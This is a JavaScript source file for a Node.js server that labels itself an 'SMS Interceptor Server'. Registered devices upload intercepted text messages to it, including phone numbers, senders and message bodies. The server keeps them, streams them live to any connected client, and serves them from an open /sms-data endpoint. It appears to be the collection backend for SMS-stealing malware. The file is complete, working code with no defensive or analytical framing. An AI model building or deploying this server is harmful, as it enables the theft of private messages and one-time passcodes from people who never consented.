const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const cors = require('cors');
const fs = require('fs');
const path = require('path');

const app = express();
const server = http.createServer(app);
const io = new Server(server, {
  cors: {
    origin: "*",
    methods: ["GET", "POST"]
  }
});

// Middleware
app.use(cors());
app.use(express.json());

// Data storage (in production, use database)
let devices = new Map();
let smsData = [];

// Device registration endpoint
app.post('/register', (req, res) => {
  try {
    const { key } = req.body;
    
    if (!key) {
      return res.status(400).json({ 
        success: false, 
        message: 'API key required' 
      });
    }

    // Generate device ID
    const deviceId = `device_${Date.now()}_${Math.random().toString(36).substr(2, 9)}`;
    
    // Store device
    devices.set(deviceId, {
      key: key,
      registeredAt: new Date(),
      lastSeen: new Date(),
      status: 'active'
    });

    console.log(`Device registered: ${deviceId} with key: ${key}`);

    res.json({
      success: true,
      deviceId: deviceId,
      message: 'Device registered successfully'
    });

  } catch (error) {
    console.error('Registration error:', error);
    res.status(500).json({
      success: false,
      message: 'Registration failed'
    });
  }
});

// SMS data endpoint
app.post('/send', async (req, res) => {
  try {
    const { phoneNumber, message, deviceId, sender, timestamp } = req.body;

    if (!deviceId || !devices.has(deviceId)) {
      return res.status(401).json({
        success: false,
        message: 'Invalid device'
      });
    }

    // Store SMS data
    const smsEntry = {
      id: `sms_${Date.now()}_${Math.random().toString(36).substr(2, 9)}`,
      deviceId,
      phoneNumber,
      message,
      sender: sender || 'Unknown',
      timestamp: timestamp || new Date().toISOString(),
      receivedAt: new Date().toISOString()
    };

    smsData.push(smsEntry);

    // Update device last seen
    if (devices.has(deviceId)) {
      devices.get(deviceId).lastSeen = new Date();
    }

    console.log(`SMS received from ${deviceId}:`, {
      phoneNumber,
      message: message.substring(0, 50) + '...',
      sender
    });

    // Emit to all connected clients (for real-time monitoring)
    io.emit('sms_received', smsEntry);

    res.json({
      success: true,
      message: 'SMS data received successfully',
      id: smsEntry.id
    });

  } catch (error) {
    console.error('SMS processing error:', error);
    res.status(500).json({
      success: false,
      message: 'Failed to process SMS data'
    });
  }
});

// Get all SMS data (for monitoring)
app.get('/sms-data', (req, res) => {
  const { deviceId } = req.query;
  
  let filteredData = smsData;
  if (deviceId) {
    filteredData = smsData.filter(sms => sms.deviceId === deviceId);
  }

  res.json({
    success: true,
    data: filteredData,
    total: filteredData.length
  });
});

// Get device list
app.get('/devices', (req, res) => {
  const deviceList = Array.from(devices.entries()).map(([id, info]) => ({
    deviceId: id,
    registeredAt: info.registeredAt,
    lastSeen: info.lastSeen,
    status: info.status
  }));

  res.json({
    success: true,
    data: deviceList,
    total: deviceList.length
  });
});

// Health check
app.get('/health', (req, res) => {
  res.json({
    success: true,
    message: 'Server is running',
    timestamp: new Date().toISOString(),
    devices: devices.size,
    totalSms: smsData.length
  });
});

// Socket.IO connection handling
io.on('connection', (socket) => {
  console.log(`Client connected: ${socket.id}`);

  // Send initial connection confirmation
  socket.emit('connected', {
    message: 'Connected to SMS interceptor server',
    deviceId: socket.handshake.auth.deviceId || 'unknown',
    timestamp: new Date().toISOString()
  });

  // Handle device authentication
  socket.on('authenticate', (data) => {
    const { deviceId, key } = data;
    
    if (devices.has(deviceId) && devices.get(deviceId).key === key) {
      socket.join(deviceId);
      socket.emit('authenticated', { success: true, deviceId });
      console.log(`Device authenticated: ${deviceId}`);
    } else {
      socket.emit('authenticated', { success: false, message: 'Invalid credentials' });
    }
  });

  // Handle heartbeat
  socket.on('heartbeat', (data) => {
    const { deviceId } = data;
    
    if (devices.has(deviceId)) {
      devices.get(deviceId).lastSeen = new Date();
      socket.emit('heartbeat_response', { 
        success: true, 
        timestamp: new Date().toISOString() 
      });
    }
  });

  // Handle disconnection
  socket.on('disconnect', () => {
    console.log(`Client disconnected: ${socket.id}`);
  });
});

// Cleanup old data (run every hour)
setInterval(() => {
  const oneHourAgo = new Date(Date.now() - 60 * 60 * 1000);
  
  // Remove old SMS data (keep last 24 hours)
  const oneDayAgo = new Date(Date.now() - 24 * 60 * 60 * 1000);
  smsData = smsData.filter(sms => new Date(sms.receivedAt) > oneDayAgo);
  
  // Mark inactive devices
  devices.forEach((device, deviceId) => {
    if (device.lastSeen < oneHourAgo) {
      device.status = 'inactive';
    }
  });

  console.log('Cleanup completed. Active devices:', devices.size);
}, 60 * 60 * 1000);

const PORT = process.env.PORT || 3000;

server.listen(PORT, () => {
  console.log(`🚀 SMS Interceptor Server running on port ${PORT}`);
  console.log(`📡 Socket.IO server ready`);
  console.log(`🌐 Health check: http://localhost:${PORT}/health`);
});
